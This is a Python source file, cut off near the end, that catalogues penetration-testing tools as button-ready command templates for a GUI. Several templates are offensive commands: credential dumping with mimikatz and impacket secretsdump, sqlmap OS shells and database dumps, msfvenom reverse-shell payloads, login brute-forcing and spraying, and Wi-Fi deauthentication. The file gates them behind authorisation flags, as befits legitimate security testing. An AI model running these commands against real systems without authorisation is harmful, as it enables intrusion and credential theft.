"""The AyaStrike tool catalog — tools, fields, and button-ready commands.

Everything here is DATA. Each :class:`Action` is one real command written out as
what it does; the GUI turns it into a button. No shell is ever used — commands
run as argument lists through :mod:`aya.core.runner`.

Command templates use ``{field}`` placeholders filled from the tool's fields.
  * a plain string item is REQUIRED — every ``{field}`` in it must be filled;
  * a list/tuple item is an OPTIONAL group — included only if all its ``{field}``
    placeholders are filled, otherwise dropped.
"""
from __future__ import annotations

import re
from dataclasses import dataclass, field as dc_field
from pathlib import Path
from typing import Callable, Optional

_ROOT = Path(__file__).resolve().parents[2]
_WORDLISTS = _ROOT / "data" / "wordlists"


def default_wordlist() -> str:
    p = _WORDLISTS / "common-passwords.txt"
    return str(p) if p.exists() else ""


def default_userlist() -> str:
    p = _WORDLISTS / "top-usernames.txt"
    return str(p) if p.exists() else ""


# --------------------------------------------------------------------------- #
#  Data model
# --------------------------------------------------------------------------- #
@dataclass
class Field:
    key: str
    label: str
    help: str = ""
    kind: str = "text"          # text | secret | file_open | file_save | interface
    default: str = ""


@dataclass
class Action:
    label: str
    desc: str                   # plain-English "what this does"
    template: list              # command template (see module docstring)
    kind: str = "cmd"           # cmd | launch | note
    authz: Optional[str] = None  # bruteforce | exploit | wifi_attack
    long: bool = False          # runs until Stopped (captures, sniffers, servers)
    hint: str = ""


@dataclass
class Tool:
    id: str
    name: str
    binary: str                 # primary executable for the install check
    summary: str
    category: str
    fields: list                # field keys this tool exposes
    actions: list
    install: str = ""
    website: str = ""
    binaries: list = dc_field(default_factory=list)   # alternative exe names
    notes: str = ""
    pkg: dict = dc_field(default_factory=dict)        # package-manager names


# --------------------------------------------------------------------------- #
#  Categories
# --------------------------------------------------------------------------- #
C_RECON = "Recon"
C_WEB = "Web Application Testing"
C_NET = "Network Analysis"
C_PASS = "Passwords & Credentials"
C_EXP = "Exploitation & Frameworks"
C_WIFI = "Wireless"
C_FOR = "Forensics & Monitoring"
CATEGORIES = [C_RECON, C_WEB, C_NET, C_PASS, C_EXP, C_WIFI, C_FOR]


# --------------------------------------------------------------------------- #
#  Shared fields
# --------------------------------------------------------------------------- #
FIELDS: dict[str, Field] = {f.key: f for f in [
    Field("target", "Target host / IP / CIDR", "e.g. 10.10.10.5 or 192.168.1.0/24"),
    Field("url", "Target URL", "e.g. http://10.10.10.5/login.php"),
    Field("domain", "Domain", "e.g. example.com or CORP.LOCAL"),
    Field("iface", "Interface", "Network adapter, e.g. eth0 / wlan0", kind="interface"),
    Field("wordlist", "Wordlist", "Password list — defaults to the bundled "
          "common-passwords list.", kind="file_open", default=default_wordlist()),
    Field("userlist", "Username list", "File of usernames — defaults to the bundled "
          "top-usernames list.", kind="file_open", default=default_userlist()),
    Field("hashfile", "Hash file", "File containing the hash(es) to crack",
          kind="file_open"),
    Field("capfile", "Capture / output file", ".cap/.pcap or output path",
          kind="file_save"),
    Field("config", "Config file", "e.g. /etc/snort/snort.conf", kind="file_open"),
    Field("outfile", "Output file", "Where to write the result", kind="file_save"),
    Field("user", "Username", "Single account name, e.g. administrator"),
    Field("password", "Password", "Single password (for auth'd actions)",
          kind="secret"),
    Field("mode", "Hash mode (-m)", "hashcat: 0=MD5 100=SHA1 1000=NTLM "
          "1800=sha512crypt 22000=WPA 13100=Kerberoast"),
    Field("format", "Hash format", "john: e.g. nt, raw-md5, sha512crypt, krb5tgs"),
    Field("mask", "Mask", "hashcat mask, e.g. ?a?a?a?a?a?a  (?l?u?d?s?a)"),
    Field("query", "Search query", "e.g. apache country:US port:443"),
    Field("apikey", "API key", "Service API key", kind="secret"),
    Field("data", "POST data", 'e.g. id=1&user=admin'),
    Field("lhost", "LHOST (your IP)", "Callback IP for the payload"),
    Field("lport", "LPORT", "Callback port", default="4444"),
    Field("payload", "Payload", "e.g. windows/x64/meterpreter/reverse_tcp"),
    Field("pformat", "Payload format", "msfvenom -f, e.g. exe, elf, raw, python"),
    Field("httpform", "http-form string", 'hydra form: '
          '"/login:user=^USER^&pass=^PASS^:F=incorrect"'),
    Field("bssid", "BSSID (AP MAC)", "e.g. AA:BB:CC:DD:EE:FF"),
    Field("channel", "Channel", "Wi-Fi channel, e.g. 6"),
    Field("client", "Client MAC", "Optional station to target; blank = broadcast"),
    Field("subnet", "Subnet (CIDR)", "e.g. 10.0.20.0/24 — a VLAN/VPN subnet to scan"),
    Field("vlanid", "VLAN ID", "802.1Q tag, e.g. 20"),
    Field("extra", "Extra flags", "Optional — any extra command-line flags to "
          "append, for full power (e.g. -T5 --min-rate 5000).", default=""),
]}


# --------------------------------------------------------------------------- #
#  Template rendering
# --------------------------------------------------------------------------- #
_TOKEN = re.compile(r"\{(\w+)\}")


def _label(key: str) -> str:
    f = FIELDS.get(key)
    return f.label if f else key


def render(template: list, vals: dict) -> list:
    """Turn a command template + field values into an argv list.

    Raises ``ValueError`` (naming the field) if a required placeholder is empty.
    """
    out: list[str] = []
    for item in template:
        if isinstance(item, (list, tuple)):          # optional group
            keys = [k for part in item for k in _TOKEN.findall(str(part))]
            if all(str(vals.get(k, "")).strip() for k in keys):
                for part in item:
                    out.append(_TOKEN.sub(lambda m: str(vals[m.group(1)]).strip(), part))
            continue
        # required string
        missing = [k for k in _TOKEN.findall(item) if not str(vals.get(k, "")).strip()]
        if missing:
            raise ValueError("Please fill in: " + ", ".join(_label(k) for k in missing))
        out.append(_TOKEN.sub(lambda m: str(vals[m.group(1)]).strip(), item))
    return out


# --------------------------------------------------------------------------- #
#  The tools
# --------------------------------------------------------------------------- #
def A(*a, **k) -> Action:       # tiny constructor alias to keep the list compact
    return Action(*a, **k)


TOOLS: list[Tool] = [

    # ====================== RECON ======================
    Tool("nmap", "Nmap", "nmap", "Network mapper — host discovery, port/service/OS "
         "detection and NSE scripting. Works on single hosts, CIDRs, VLAN/VPN "
         "subnets — anything routable.", C_RECON, ["target", "subnet"], [
        A("Quick scan", "Fast scan of the top 100 ports.",
          ["nmap", "-T4", "-F", "{target}"]),
        A("Full TCP + version + OS", "SYN-scan all 65535 ports with service and OS "
          "detection (needs root).", ["nmap", "-sS", "-sV", "-O", "-p-", "{target}"]),
        A("Aggressive scan (-A)", "OS + version + default scripts + traceroute in one "
          "fast, loud pass.", ["nmap", "-A", "-T4", "{target}"]),
        A("Vuln + CVE scripts", "Run the 'vuln' NSE category and flag known CVEs.",
          ["nmap", "-sV", "--script", "vuln", "{target}"], long=True),
        A("Default scripts + versions", "Service versions plus the safe default NSE "
          "scripts (-sC -sV).", ["nmap", "-sC", "-sV", "{target}"]),
        A("All ports, max speed", "Every TCP port as fast as the network allows.",
          ["nmap", "-p-", "-T4", "--min-rate", "2000", "{target}"], long=True),
        A("UDP top ports", "Scan the 50 most common UDP ports (slow).",
          ["nmap", "-sU", "--top-ports", "50", "{target}"], long=True),
        A("Firewall / IDS evasion", "Fragmented, slow, decoy-friendly scan.",
          ["nmap", "-sS", "-f", "-T2", "{target}"], long=True),
        A("Ping sweep a subnet", "Find live hosts across a VLAN/VPN subnet (no port "
          "scan).", ["nmap", "-sn", "{subnet}"]),
        A("Scan a whole subnet", "Service-scan every host on a VLAN/VPN subnet.",
          ["nmap", "-sV", "-T4", "-F", "{subnet}"], long=True),
    ], install="Kali: preinstalled · Debian/Ubuntu: sudo apt install nmap · "
       "Windows: https://nmap.org/download.html", website="https://nmap.org",
       notes="Put a VLAN/VPN subnet (e.g. 10.0.20.0/24) in the Subnet field and use "
       "the subnet actions. Use the VLAN / VPN Discovery tool (Network Analysis) to "
       "find your subnets first."),

    Tool("amass", "OWASP Amass", "amass", "In-depth DNS/subdomain enumeration and "
         "attack-surface mapping.", C_RECON, ["domain"], [
        A("Passive subdomain enum", "Enumerate subdomains from passive OSINT sources "
          "only (no traffic to the target).",
          ["amass", "enum", "-passive", "-d", "{domain}"]),
        A("Active subdomain enum", "Resolve and brute-force subdomains actively.",
          ["amass", "enum", "-active", "-d", "{domain}"], long=True),
        A("Intel (org footprint)", "Discover root domains related to the target org.",
          ["amass", "intel", "-d", "{domain}"]),
    ], install="Kali: sudo apt install amass · Snap: sudo snap install amass · "
       "Go: go install github.com/owasp-amass/amass/v4/...@master",
       website="https://github.com/owasp-amass/amass"),

    Tool("shodan", "Shodan CLI", "shodan", "Query the Shodan internet-scan search "
         "engine from the terminal.", C_RECON, ["target", "query", "apikey"], [
        A("Initialize API key", "Save your Shodan API key (run this once).",
          ["shodan", "init", "{apikey}"]),
        A("My IP", "Show your current public IP as Shodan sees it.",
          ["shodan", "myip"]),
        A("Host lookup", "All of Shodan's data on a host: ports, banners, CVEs.",
          ["shodan", "host", "{target}"]),
        A("Search", "Search the Shodan index for matching hosts.",
          ["shodan", "search", "{query}"]),
        A("Count", "How many hosts match a query (no result download).",
          ["shodan", "count", "{query}"]),
    ], install="pip install shodan, then 'shodan init <API key>'. Get a key at "
       "https://account.shodan.io", website="https://cli.shodan.io"),

    Tool("maltego", "Maltego", "maltego", "Visual OSINT link-analysis / graphing "
         "tool (GUI).", C_RECON, [], [
        A("Launch Maltego", "Open the Maltego graphing GUI.", ["maltego"],
          kind="launch"),
    ], install="Kali: sudo apt install maltego · else https://www.maltego.com/downloads/",
       website="https://www.maltego.com", notes="GUI application."),

    # ================ WEB APPLICATION TESTING ================
    Tool("sqlmap", "sqlmap", "sqlmap", "Automatic SQL-injection detection and "
         "exploitation.", C_WEB, ["url", "data"], [
        A("Test URL for SQLi", "Probe the URL's parameters for injection (automated, "
          "no prompts).", ["sqlmap", "-u", "{url}", "--batch"]),
        A("Deep test (level/risk max)", "Maximum coverage: --level=5 --risk=3 tries "
          "every technique and place.", ["sqlmap", "-u", "{url}", "--batch",
          "--level=5", "--risk=3"], long=True),
        A("Enumerate databases", "Confirm injection and list the DBMS databases.",
          ["sqlmap", "-u", "{url}", "--batch", "--dbs"]),
        A("Enumerate tables", "List tables across the accessible databases.",
          ["sqlmap", "-u", "{url}", "--batch", "--tables"]),
        A("Dump current DB", "Extract the tables/data of the current database.",
          ["sqlmap", "-u", "{url}", "--batch", "--dump"], authz="exploit"),
        A("Dump everything", "Dump all databases (large, intrusive).",
          ["sqlmap", "-u", "{url}", "--batch", "--dump-all"], authz="exploit",
          long=True),
        A("OS shell", "Try to get an interactive OS shell via the injection.",
          ["sqlmap", "-u", "{url}", "--batch", "--os-shell"], authz="exploit",
          kind="launch"),
        A("Crawl site + test forms", "Spider the site and test discovered forms.",
          ["sqlmap", "-u", "{url}", "--batch", "--crawl=2", "--forms"], long=True),
        A("Test POST request", "Inject into POST body parameters.",
          ["sqlmap", "-u", "{url}", "--data={data}", "--batch"]),
    ], install="Kali: preinstalled · else: pip install sqlmap or git clone "
       "https://github.com/sqlmapproject/sqlmap", website="https://sqlmap.org",
       notes="SQL-injection testing. Dumping data is gated."),

    Tool("nikto", "Nikto", "nikto", "Web-server scanner for dangerous files, outdated "
         "software and misconfigurations.", C_WEB, ["url"], [
        A("Scan web server", "Full Nikto scan of the target web server.",
          ["nikto", "-h", "{url}"], long=True),
        A("Scan over SSL", "Force an HTTPS/SSL scan.",
          ["nikto", "-h", "{url}", "-ssl"], long=True),
        A("All test tunings", "Run every Nikto test category (-Tuning x).",
          ["nikto", "-h", "{url}", "-Tuning", "x"], long=True),
    ], install="Kali: preinstalled · Debian/Ubuntu: sudo apt install nikto",
       website="https://github.com/sullo/nikto"),

    Tool("ffuf", "ffuf", "ffuf", "Fast web fuzzer for directories, vhosts and "
         "parameters. Put FUZZ where the wordlist should be injected.", C_WEB,
         ["url", "domain", "wordlist"], [
        A("Directory / file fuzz", "Brute-force paths: requests {url}/FUZZ for each "
          "wordlist entry.", ["ffuf", "-u", "{url}/FUZZ", "-w", "{wordlist}"]),
        A("Virtual-host fuzz", "Fuzz the Host header to find vhosts on the target.",
          ["ffuf", "-u", "{url}", "-H", "Host: FUZZ.{domain}", "-w", "{wordlist}"]),
        A("Parameter fuzz", "Discover hidden GET parameters: {url}?FUZZ=1.",
          ["ffuf", "-u", "{url}?FUZZ=1", "-w", "{wordlist}"]),
    ], install="Kali: sudo apt install ffuf · Go: go install "
       "github.com/ffuf/ffuf/v2@latest", website="https://github.com/ffuf/ffuf",
       notes="Point 'Wordlist' at a directory list (e.g. SecLists) for best results."),

    Tool("nuclei", "Nuclei", "nuclei", "Template-based vulnerability scanner "
         "(ProjectDiscovery).", C_WEB, ["url"], [
        A("Scan URL", "Run all community templates against the target.",
          ["nuclei", "-u", "{url}"], long=True),
        A("Scan — critical & high only", "Only report critical/high severity hits.",
          ["nuclei", "-u", "{url}", "-severity", "critical,high"], long=True),
        A("Update templates", "Pull the latest nuclei-templates.",
          ["nuclei", "-update-templates"]),
    ], install="Kali: sudo apt install nuclei · Go: go install "
       "github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest",
       website="https://github.com/projectdiscovery/nuclei"),

    Tool("burpsuite", "Burp Suite", "burpsuite", "The industry-standard web proxy / "
         "app-testing platform (GUI).", C_WEB, [], [
        A("Launch Burp Suite", "Open Burp Suite. Set your browser proxy to "
          "127.0.0.1:8080 to intercept.", ["burpsuite"], kind="launch"),
    ], install="Kali: preinstalled · else https://portswigger.net/burp/releases",
       website="https://portswigger.net/burp", notes="GUI. Proxy defaults to :8080."),

    Tool("zaproxy", "OWASP ZAP", "zaproxy", "OWASP's free web app scanner / proxy.",
         C_WEB, ["url"], [
        A("Launch ZAP (GUI)", "Open the ZAP desktop app.", ["zaproxy"], kind="launch"),
        A("Baseline scan", "Headless passive baseline scan of the URL.",
          ["zap-baseline.py", "-t", "{url}"], long=True),
        A("Start ZAP daemon", "Run ZAP headless as a proxy/API on :8080.",
          ["zaproxy", "-daemon", "-host", "127.0.0.1", "-port", "8080"],
          kind="launch"),
    ], install="Kali: sudo apt install zaproxy · else "
       "https://www.zaproxy.org/download/", website="https://www.zaproxy.org",
       binaries=["zaproxy", "zap.sh", "zap-baseline.py"]),

    # ==================== NETWORK ANALYSIS ====================
    Tool("netdiscover", "VLAN / VPN Discovery", "nmap", "Recognise the network "
         "segmentation you're attached to — VLAN sub-interfaces, VPN/tunnel "
         "interfaces and reachable subnets — then scan them.", C_NET,
         ["iface", "subnet", "vlanid"], [
        A("Detect VLAN / VPN segmentation", "List local interfaces and label each as "
          "VLAN, VPN or Ethernet, with VLAN IDs and the subnets you can reach.",
          ["segmentation"], kind="builtin"),
        A("List reachable subnets", "Just the private subnets derived from your "
          "interfaces — paste one into the Subnet field to scan it.",
          ["subnets"], kind="builtin"),
        A("Ping sweep a subnet", "Find live hosts on a VLAN/VPN subnet (nmap -sn).",
          ["nmap", "-sn", "{subnet}"]),
        A("Scan a subnet (service)", "Service-scan every host on a VLAN/VPN subnet.",
          ["nmap", "-sV", "-T4", "-F", "{subnet}"], long=True),
        A("Create VLAN sub-interface (Linux)", "Tag onto a VLAN on a trunk port: "
          "ip link add … type vlan id N (needs root; Linux only).",
          ["sudo", "ip", "link", "add", "link", "{iface}", "name",
           "{iface}.{vlanid}", "type", "vlan", "id", "{vlanid}"], authz="exploit"),
    ], install="Uses your interface tooling + nmap (sudo apt install nmap). "
       "Interface detection also uses psutil if installed (pip install psutil).",
       website="https://nmap.org",
       notes="Detection works on Windows, Linux and macOS. VLANs that are routed to "
       "you are reachable by subnet with no tagging — just scan the subnet. The "
       "'Create VLAN sub-interface' action is for riding a trunk on Linux and is "
       "gated."),

    Tool("tcpdump", "tcpdump", "tcpdump", "Command-line packet capture and analysis.",
         C_NET, ["iface", "capfile"], [
        A("Live capture", "Sniff and print packets on the interface (-nn = no DNS/port "
          "name lookups).", ["tcpdump", "-i", "{iface}", "-nn"], long=True),
        A("Capture to file", "Write raw packets to a .pcap for later analysis.",
          ["tcpdump", "-i", "{iface}", "-w", "{capfile}"], long=True),
        A("Read a capture file", "Replay/print packets from a saved .pcap.",
          ["tcpdump", "-r", "{capfile}", "-nn"]),
        A("Web traffic only", "Capture just HTTP/HTTPS (ports 80 & 443).",
          ["tcpdump", "-i", "{iface}", "-nn", "port", "80", "or", "port", "443"],
          long=True),
    ], install="Kali: preinstalled · Debian/Ubuntu: sudo apt install tcpdump "
       "(needs root)", website="https://www.tcpdump.org"),

    Tool("snort", "Snort", "snort", "Open-source network intrusion detection / "
         "prevention system.", C_NET, ["iface", "config"], [
        A("Show version", "Print the Snort version and build options.",
          ["snort", "-V"]),
        A("Sniffer mode", "Print packet headers live (like tcpdump).",
          ["snort", "-i", "{iface}", "-v"], long=True),
        A("Test configuration", "Validate the rules/config file without running.",
          ["snort", "-T", "-c", "{config}"]),
        A("IDS mode (alerts to console)", "Run detection against live traffic using "
          "your ruleset.", ["snort", "-i", "{iface}", "-c", "{config}",
                            "-A", "console"], long=True),
    ], install="Kali: sudo apt install snort · https://www.snort.org/downloads",
       website="https://www.snort.org"),

    Tool("bettercap", "bettercap", "bettercap", "Swiss-army tool for network attacks "
         "and monitoring (MITM, sniffing, Wi-Fi/BLE).", C_NET, ["iface"], [
        A("Launch on interface", "Start the bettercap interactive session on the "
          "interface.", ["bettercap", "-iface", "{iface}"], kind="launch",
          authz="exploit"),
        A("Network recon", "Auto-start host discovery (net.probe).",
          ["bettercap", "-iface", "{iface}", "-eval", "net.probe on"], long=True,
          authz="exploit"),
    ], install="Kali: sudo apt install bettercap · https://www.bettercap.org/installation/",
       website="https://www.bettercap.org",
       notes="Active MITM capabilities are gated. Interactive — use the launched "
       "window to drive it."),

    Tool("openvas", "OpenVAS / GVM", "gvm-check-setup", "Greenbone/OpenVAS network "
         "vulnerability scanner.", C_NET, [], [
        A("Check setup", "Verify the GVM/OpenVAS installation is ready.",
          ["gvm-check-setup"]),
        A("Start services", "Bring up the Greenbone services, then browse to "
          "https://127.0.0.1:9392.", ["gvm-start"], kind="launch"),
        A("Update vuln feeds", "Sync the NVT/SCAP/CERT feeds (slow, large download).",
          ["greenbone-feed-sync"], long=True),
    ], install="Kali: sudo apt install gvm, then sudo gvm-setup",
       website="https://greenbone.github.io/docs/",
       binaries=["gvm-check-setup", "openvas", "gvm-start"],
       notes="Web UI at https://127.0.0.1:9392 once services are up."),

    # ================ PASSWORDS & CREDENTIALS ================
    Tool("hashcat", "Hashcat", "hashcat", "The world's fastest GPU-accelerated "
         "password/hash cracker.", C_PASS, ["hashfile", "wordlist", "mode", "mask"], [
        A("Dictionary attack", "Hash each wordlist entry and compare (-a 0). Set the "
          "hash mode (-m).", ["hashcat", "-m", "{mode}", "-a", "0",
                              "{hashfile}", "{wordlist}"]),
        A("Dictionary + rules (best64)", "Dictionary attack with the best64 mangling "
          "rules for far more coverage.", ["hashcat", "-m", "{mode}", "-a", "0",
          "{hashfile}", "{wordlist}", "-r", "/usr/share/hashcat/rules/best64.rule"]),
        A("Brute force (mask)", "Try every candidate matching the mask (-a 3).",
          ["hashcat", "-m", "{mode}", "-a", "3", "{hashfile}", "{mask}"]),
        A("Show cracked", "Print already-cracked hashes from the potfile.",
          ["hashcat", "-m", "{mode}", "{hashfile}", "--show"]),
        A("Identify hash type", "Guess the -m mode(s) for the given hashes.",
          ["hashcat", "--identify", "{hashfile}"]),
        A("Benchmark", "Benchmark your hardware across hash modes.",
          ["hashcat", "-b"]),
    ], install="Kali: preinstalled · https://hashcat.net/hashcat/ · needs GPU "
       "drivers (OpenCL/CUDA) for full speed", website="https://hashcat.net",
       notes="Offline cracking of hashes you are authorised to crack."),

    Tool("john", "John the Ripper", "john", "Classic CPU password cracker with smart "
         "hash autodetection.", C_PASS, ["hashfile", "wordlist", "format"], [
        A("Auto crack", "Let John detect the format and run its default order.",
          ["john", "{hashfile}"]),
        A("Wordlist attack", "Crack using a specific wordlist.",
          ["john", "--wordlist={wordlist}", "{hashfile}"]),
        A("Wordlist + format", "Wordlist attack forcing a specific hash format.",
          ["john", "--format={format}", "--wordlist={wordlist}", "{hashfile}"]),
        A("Show cracked", "Print passwords John has already recovered.",
          ["john", "--show", "{hashfile}"]),
        A("Incremental (brute)", "Pure brute-force / incremental mode.",
          ["john", "--incremental", "{hashfile}"]),
    ], install="Kali: preinstalled · Debian/Ubuntu: sudo apt install john · "
       "jumbo build: https://github.com/openwall/john", website="https://www.openwall.com/john/",
       notes="Tip: convert captures first (e.g. zip2john, ssh2john) to a hash file."),

    Tool("hydra", "Hydra", "hydra", "THC Hydra — fast online login brute-forcer for "
         "many protocols.", C_PASS, ["target", "user", "userlist", "wordlist",
                                      "httpform"], [
        A("SSH — single user", "Brute-force one SSH account with the wordlist.",
          ["hydra", "-l", "{user}", "-P", "{wordlist}", "ssh://{target}"],
          authz="bruteforce"),
        A("FTP — single user", "Brute-force one FTP account.",
          ["hydra", "-l", "{user}", "-P", "{wordlist}", "ftp://{target}"],
          authz="bruteforce"),
        A("RDP — single user", "Brute-force one RDP account.",
          ["hydra", "-l", "{user}", "-P", "{wordlist}", "rdp://{target}"],
          authz="bruteforce"),
        A("SMB — single user", "Brute-force one SMB account.",
          ["hydra", "-l", "{user}", "-P", "{wordlist}", "smb://{target}"],
          authz="bruteforce"),
        A("Userlist × wordlist (SSH)", "Spray every username against every password "
          "over SSH.", ["hydra", "-L", "{userlist}", "-P", "{wordlist}",
                        "ssh://{target}"], authz="bruteforce"),
        A("HTTP POST form", "Brute-force a web login form (fill the http-form string).",
          ["hydra", "-l", "{user}", "-P", "{wordlist}", "{target}",
           "http-post-form", "{httpform}"], authz="bruteforce"),
    ], install="Kali: preinstalled · Debian/Ubuntu: sudo apt install hydra",
       website="https://github.com/vanhauser-thc/thc-hydra",
       notes="Active online brute force — requires the 'bruteforce' authorisation."),

    Tool("crackmapexec", "CrackMapExec / NetExec", "crackmapexec", "Swiss-army knife "
         "for Active Directory / SMB assessment and spraying.", C_PASS,
         ["target", "user", "password", "userlist", "wordlist"], [
        A("SMB enumerate", "Fingerprint the host over SMB (name, domain, signing, OS).",
          ["crackmapexec", "smb", "{target}"]),
        A("Validate credentials", "Check a single username/password over SMB.",
          ["crackmapexec", "smb", "{target}", "-u", "{user}", "-p", "{password}"],
          authz="bruteforce"),
        A("Password spray", "Try one password against a list of users (spray).",
          ["crackmapexec", "smb", "{target}", "-u", "{userlist}", "-p", "{password}"],
          authz="bruteforce"),
        A("List shares", "Authenticate and list readable/writable SMB shares.",
          ["crackmapexec", "smb", "{target}", "-u", "{user}", "-p", "{password}",
           "--shares"], authz="bruteforce"),
    ], install="Kali: sudo apt install crackmapexec · or pipx install netexec "
       "(the maintained fork, command: nxc)", website="https://www.netexec.wiki",
       binaries=["crackmapexec", "cme", "nxc"],
       notes="Modern fork is NetExec ('nxc'). Credential checks are gated."),

    Tool("mimikatz", "Mimikatz", "mimikatz", "Windows credential extraction "
         "(LSASS secrets, tickets, DPAPI). Windows only.", C_PASS, [], [
        A("Launch Mimikatz", "Open the interactive mimikatz console (run as "
          "Administrator).", ["mimikatz"], kind="launch"),
        A("Dump logon passwords", "privilege::debug + sekurlsa::logonpasswords — "
          "dumps cached credentials from LSASS.",
          ["mimikatz", "privilege::debug", "sekurlsa::logonpasswords", "exit"],
          authz="exploit"),
    ], install="Windows only. https://github.com/gentilkiwi/mimikatz/releases "
       "(AV will flag it — exclude in your lab).",
       website="https://github.com/gentilkiwi/mimikatz",
       binaries=["mimikatz", "mimikatz.exe"],
       notes="Windows-only, needs local admin / SYSTEM. Dumping is gated."),

    # ================ EXPLOITATION & FRAMEWORKS ================
    Tool("metasploit", "Metasploit Framework", "msfconsole", "The exploitation "
         "framework — launch the console, build payloads, and search/run modules.",
         C_EXP, ["lhost", "lport", "payload", "pformat", "outfile"], [
        A("Launch msfconsole", "Open the full Metasploit console to search and run "
          "exploits, auxiliary and post modules.", ["msfconsole"], kind="launch"),
        A("Generate payload (msfvenom)", "Build a standalone payload with msfvenom "
          "(e.g. a reverse-shell executable).",
          ["msfvenom", "-p", "{payload}", "LHOST={lhost}", "LPORT={lport}",
           "-f", "{pformat}", "-o", "{outfile}"], authz="exploit"),
        A("Update Metasploit", "Update the framework (apt-based installs).",
          ["msfupdate"]),
    ], install="Kali: preinstalled · else "
       "https://docs.metasploit.com/docs/using-metasploit/getting-started/",
       website="https://www.metasploit.com",
       notes="msfconsole is interactive — it opens in its own terminal window. "
       "Searching and launching modules is done there."),

    Tool("impacket", "Impacket", "impacket-secretsdump", "Python toolkit of network "
         "protocol scripts — a red-team AD staple.", C_EXP,
         ["target", "domain", "user", "password", "userlist"], [
        A("secretsdump", "Dump SAM / LSA / NTDS secrets from the target.",
          ["impacket-secretsdump", "{domain}/{user}:{password}@{target}"],
          authz="exploit"),
        A("psexec shell", "Get a SYSTEM shell via the PsExec technique.",
          ["impacket-psexec", "{domain}/{user}:{password}@{target}"],
          authz="exploit"),
        A("GetNPUsers (AS-REP roast)", "Find accounts with no pre-auth and request "
          "their AS-REP hashes.", ["impacket-GetNPUsers", "{domain}/",
          "-usersfile", "{userlist}", "-no-pass", "-dc-ip", "{target}"]),
        A("GetUserSPNs (Kerberoast)", "Request service-ticket hashes for SPN accounts.",
          ["impacket-GetUserSPNs", "{domain}/{user}:{password}", "-dc-ip", "{target}",
           "-request"], authz="exploit"),
        A("smbclient", "Interactive SMB client against the target.",
          ["impacket-smbclient", "{domain}/{user}:{password}@{target}"],
          kind="launch", authz="exploit"),
    ], install="Kali: sudo apt install python3-impacket · pip: pip install impacket "
       "(scripts are named secretsdump.py etc.)",
       website="https://github.com/fortra/impacket",
       binaries=["impacket-secretsdump", "secretsdump.py"],
       notes="Kali names the scripts impacket-*. A pip install names them *.py."),

    Tool("bloodhound", "BloodHound", "bloodhound", "Graph-based Active Directory "
         "attack-path analysis.", C_EXP, ["domain", "user", "password", "target"], [
        A("Launch BloodHound (GUI)", "Open the BloodHound UI (needs neo4j running).",
          ["bloodhound"], kind="launch"),
        A("Collect data (Python)", "Run the Python ingestor to gather AD data for "
          "import.", ["bloodhound-python", "-u", "{user}", "-p", "{password}",
          "-d", "{domain}", "-ns", "{target}", "-c", "All"], authz="exploit"),
    ], install="GUI: https://github.com/SpecterOps/BloodHound · Collector: "
       "pipx install bloodhound (bloodhound-python). Needs neo4j for the GUI.",
       website="https://bloodhound.readthedocs.io",
       binaries=["bloodhound", "bloodhound-python"]),

    Tool("setoolkit", "Social-Engineer Toolkit (SET)", "setoolkit", "Framework for "
         "social-engineering attacks (phishing, credential harvesting).", C_EXP, [], [
        A("Launch SET", "Open the interactive Social-Engineer Toolkit menu.",
          ["setoolkit"], kind="launch", authz="exploit"),
    ], install="Kali: preinstalled · git clone "
       "https://github.com/trustedsec/social-engineer-toolkit",
       website="https://github.com/trustedsec/social-engineer-toolkit",
       notes="Interactive and powerful — gated. Authorised phishing simulations only."),

    Tool("cobaltstrike", "Cobalt Strike", "cobaltstrike", "Commercial adversary-"
         "simulation / C2 platform (licensed).", C_EXP, [], [
        A("Launch client", "Open the Cobalt Strike client (requires a licence and a "
          "running team server).", ["cobaltstrike"], kind="launch", authz="exploit"),
    ], install="Commercial — licensed from Fortra: https://www.cobaltstrike.com",
       website="https://www.cobaltstrike.com",
       notes="Licensed product; AyaStrike only launches your installed client."),

    # ==================== WIRELESS ====================
    Tool("aircrack", "Aircrack-ng suite", "aircrack-ng", "The classic Wi-Fi auditing "
         "suite: monitor mode, capture, deauth and WEP/WPA cracking.", C_WIFI,
         ["iface", "bssid", "channel", "client", "capfile", "wordlist"], [
        A("List adapters", "Show wireless adapters and their monitor-mode status.",
          ["airmon-ng"]),
        A("Monitor mode ON", "Put the adapter into monitor mode (creates e.g. "
          "wlan0mon).", ["airmon-ng", "start", "{iface}", ["{channel}"]],
          authz="wifi_attack"),
        A("Monitor mode OFF", "Return the adapter to managed mode.",
          ["airmon-ng", "stop", "{iface}"]),
        A("Check interfering processes", "List processes that can disrupt monitor mode.",
          ["airmon-ng", "check"]),
        A("Scan networks", "Live survey of nearby APs and clients (runs until Stop).",
          ["airodump-ng", "{iface}"], long=True,
          hint="Note the target BSSID and channel, then use Capture."),
        A("Capture handshake", "Lock onto one AP/channel and write a capture waiting "
          "for a WPA handshake.", ["airodump-ng", "--bssid", "{bssid}", "-c",
          "{channel}", "-w", "{capfile}", "{iface}"], long=True, authz="wifi_attack",
          hint="Deauth a client in parallel to force a handshake. Stop when the header "
          "shows 'WPA handshake'."),
        A("Deauth", "Send deauthentication frames to the AP (optionally one client).",
          ["aireplay-ng", "--deauth", "5", "-a", "{bssid}", ["-c", "{client}"],
           "{iface}"], authz="wifi_attack"),
        A("Crack WPA/WPA2", "Dictionary-crack a captured WPA handshake.",
          ["aircrack-ng", "-w", "{wordlist}", "-b", "{bssid}", "{capfile}"]),
        A("Crack WEP", "Recover a WEP key from captured IVs.",
          ["aircrack-ng", "{capfile}"]),
    ], install="Kali: preinstalled · Debian/Ubuntu: sudo apt install aircrack-ng",
       website="https://www.aircrack-ng.org",
       binaries=["aircrack-ng", "airmon-ng", "airodump-ng", "aireplay-ng"],
       notes="Needs a monitor-mode-capable adapter + root. Active attacks are gated."),

    Tool("kismet", "Kismet", "kismet", "Wireless network/device detector, sniffer and "
         "WIDS.", C_WIFI, ["iface"], [
        A("Launch on interface", "Start Kismet capturing on the adapter, then browse "
          "to http://localhost:2501.", ["kismet", "-c", "{iface}"], kind="launch"),
        A("Launch server", "Start the Kismet server/UI (add sources in the web UI).",
          ["kismet"], kind="launch"),
    ], install="Kali: sudo apt install kismet · https://www.kismetwireless.net/packages/",
       website="https://www.kismetwireless.net",
       notes="Web UI at http://localhost:2501 after launch."),

    # ================ FORENSICS & MONITORING ================
    Tool("autopsy", "Autopsy", "autopsy", "Digital-forensics platform (disk images, "
         "file recovery, timeline).", C_FOR, [], [
        A("Launch Autopsy", "Start Autopsy. The classic build opens a web UI at "
          "http://localhost:9999/autopsy.", ["autopsy"], kind="launch"),
